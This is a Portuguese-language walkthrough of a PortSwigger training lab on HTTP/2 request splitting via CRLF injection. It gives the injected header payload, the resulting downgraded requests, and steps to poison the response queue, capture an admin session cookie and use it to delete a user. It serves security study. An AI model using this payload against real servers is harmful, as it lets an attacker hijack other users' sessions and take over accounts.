# Lab 14 — HTTP/2 TE request smuggling via CRLF injection (Request Splitting)

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/request-smuggling/advanced/lab-http2-request-splitting-via-crlf-injection  
**Categoria:** HTTP Request Smuggling

## Objetivo
Usar CRLF injection para **request splitting** — injetar uma requisição HTTP completa via header — causando response queue poisoning. Capturar a sessão do admin e deletar `carlos`.

## Vulnerabilidade
**Request Splitting via CRLF + Response Queue Poisoning**: Diferente do Lab 13 (que smuggla um prefixo de requisição), este lab smuggla uma **requisição completa** injetando-a no valor de um header HTTP/2. O front-end, ao fazer o downgrade, gera dois conjuntos de headers distintos no HTTP/1.1. O back-end interpreta como duas requisições separadas, gera duas respostas, e a fila de respostas fica dessincronizada.

## Configuração do Burp Suite
- Protocolo: **HTTP/2** no Inspector
- Use **Shift+Enter** no Inspector para inserir newlines reais no valor do header
- Mude o path para `/x` (endpoint inexistente — facilita identificar respostas capturadas)
- A linha em branco no valor do header é obrigatória para completar os headers da requisição injetada

## Passos para resolver
1. Configure protocolo HTTP/2 e mude o path para `/x`
2. Adicione novo header via Inspector com request splitting completo (veja abaixo)
3. Envie a requisição → deve receber 404 (normal para `/x`)
4. Aguarde ~5 segundos
5. Reenvie qualquer GET → pode receber resposta de outro usuário
6. Repita até capturar `302 Found` com `Set-Cookie: session=...` do admin
7. Use o cookie para acessar `/admin` e deletar `carlos`

## Payload HTTP Raw

### Header a adicionar via Inspector do Burp:
- **Nome:** `foo`
- **Valor** (pressionar Shift+Enter entre cada linha — incluindo a linha em branco):
  ```
  bar
  
  GET /x HTTP/1.1
  Host: SEU-LAB-ID.web-security-academy.net
  ```

*(A linha em branco entre `bar` e `GET /x` é obrigatória — termina os headers da primeira requisição e inicia a segunda)*

### Requisição para acessar admin com sessão roubada:
```http
GET /admin HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=COOKIE-DO-ADMIN
```

### Requisição para deletar carlos:
```http
GET /admin/delete?username=carlos HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=COOKIE-DO-ADMIN
```

## Por que funciona
1. **No HTTP/2:** o header `foo` contém um valor com newlines binários (permitido no framing HTTP/2)
2. **No downgrade HTTP/2 → HTTP/1.1:** o front-end converte cada `\n` em `\r\n` dentro do valor
3. O HTTP/1.1 resultante que chega ao back-end contém:
   ```http
   POST /x HTTP/1.1
   Host: SEU-LAB-ID.web-security-academy.net
   foo: bar
   
   GET /x HTTP/1.1
   Host: SEU-LAB-ID.web-security-academy.net
   ```
4. O back-end vê a linha em branco após `foo: bar` como fim dos headers da primeira requisição — sem corpo (primeira requisição completa)
5. `GET /x HTTP/1.1\r\nHost: ...\r\n` é interpretado como **segunda requisição completa**
6. Back-end gera **duas respostas**: 404 para `POST /x` e 404 para `GET /x`
7. Front-end recebe Resposta 1 (sua resposta) → Resposta 2 fica na fila
8. Próxima requisição de qualquer usuário recebe Resposta 2 (sessão de outro usuário)

| Comparação | Lab 13 | Lab 14 |
|------------|--------|--------|
| Técnica | Smuggla prefixo de requisição | Smuggla requisição completa |
| Ataque | Captura cookie via reflexão | Response queue poisoning |
| Resultado | Cookie da vítima no histórico | Troca de respostas entre usuários |
